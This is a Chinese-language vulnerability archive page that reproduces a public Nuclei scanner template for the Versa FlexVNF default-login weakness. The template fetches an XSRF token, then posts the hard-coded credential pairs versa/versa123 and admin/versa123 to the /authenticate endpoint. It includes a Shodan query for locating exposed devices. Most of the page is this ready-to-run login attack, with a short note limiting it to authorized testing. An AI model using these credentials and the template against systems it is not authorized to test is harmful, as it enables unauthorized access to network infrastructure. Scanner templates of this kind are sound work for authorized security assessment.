---
title: 'versa-flexvnf-default-login: Versa FlexVNF - Default Login'
cve: ''
severity: 高危
type: ''
vendor: versa-networks
product: Versa FlexVNF
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/versa/versa-flexvnf-default-login.yaml
biupoc_url: https://poc.biu.life/ti/_Bv3KgemsLyoKUorXULb-tpg0AJC7tEBZe-Tc8HHGEnVU6jfvboOAem9qDp9Ju08CD4N_AKC31eZ9RRkZeZZLzLJy2Nlhjhh
references:
- https://support.versa-networks.com/support/solutions/articles/23000010329-versa-flexvnf-user-management
- https://s4e.io/tools/versa-flexvnf-default-login-scanner
- https://www.networktcpip.com/post/versa-sd-wan-flexvnf-notes-5
- https://support.versa-networks.com/support/solutions/articles/23000008849-installing-versa-flexvnf-using-usb-on-a-white-box
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/versa/versa-flexvnf-default-login.yaml
- https://support.versa-networks.com/support/solutions/articles/23000022646-how-to-change-default-accounts-and-credentials-in-versa-sdwan
- https://www.networktcpip.com/post/versa-sd-wan-director-notes-2
- https://support.versa-networks.com/support/solutions/articles/23000024018-flexvnf-vm-password-recovery
---

# versa-flexvnf-default-login: Versa FlexVNF - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_Bv3KgemsLyoKUorXULb-tpg0AJC7tEBZe-Tc8HHGEnVU6jfvboOAem9qDp9Ju08CD4N_AKC31eZ9RRkZeZZLzLJy2Nlhjhh) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Versa FlexVNF
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Versa FlexVNF contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: versa-flexvnf-default-login

info:
  name: Versa FlexVNF - Default Login
  author: c-sh0
  severity: high
  description: Versa FlexVNF contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://versa-networks.com/products/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:o:versa-networks:versa_operating_system:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 4
    shodan-query: title:"Flex VNF Web-UI"
    product: versa_operating_system
    vendor: versa-networks
  tags: default-login,versa,flexvnf,vuln

http:
  - raw:
      - |
        GET /authenticate HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /authenticate HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json;charset=UTF-8
        CSRF-Token: {{xsrf_token}}

        {"username":"{{username}}","password":"{{password}}"}

    attack: pitchfork
    payloads:
      username:
        - versa
        - admin
      password:
        - versa123
        - versa123
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "{\"username\":\"{{username}}\",\"error\":false}"

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        name: xsrf_token
        group: 1
        internal: true
        part: header
        regex:
          - '(?i)Set-Cookie: XSRF-TOKEN=([A-Za-z0-9_.-]+)'
# digest: 4b0a00483046022100ab753b9a456a58328a08c074727ec0f81b0cedef80deaf31821309416d075da7022100a2c9451e78034ec3164ca34c91b979f89bbfafb0f24e4e0bbc07c4ef92b2b433:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_versa-flexvnf-default-login-versa-flexvnf-default-login.yaml`](../../pocs/2025/2025_versa-flexvnf-default-login-versa-flexvnf-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/versa/versa-flexvnf-default-login.yaml
- https://support.versa-networks.com/support/solutions/articles/23000010329-versa-flexvnf-user-management
- https://s4e.io/tools/versa-flexvnf-default-login-scanner
- https://www.networktcpip.com/post/versa-sd-wan-flexvnf-notes-5
- https://support.versa-networks.com/support/solutions/articles/23000008849-installing-versa-flexvnf-using-usb-on-a-white-box
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/versa/versa-flexvnf-default-login.yaml
- https://support.versa-networks.com/support/solutions/articles/23000022646-how-to-change-default-accounts-and-credentials-in-versa-sdwan
- https://www.networktcpip.com/post/versa-sd-wan-director-notes-2
- https://support.versa-networks.com/support/solutions/articles/23000024018-flexvnf-vm-password-recovery
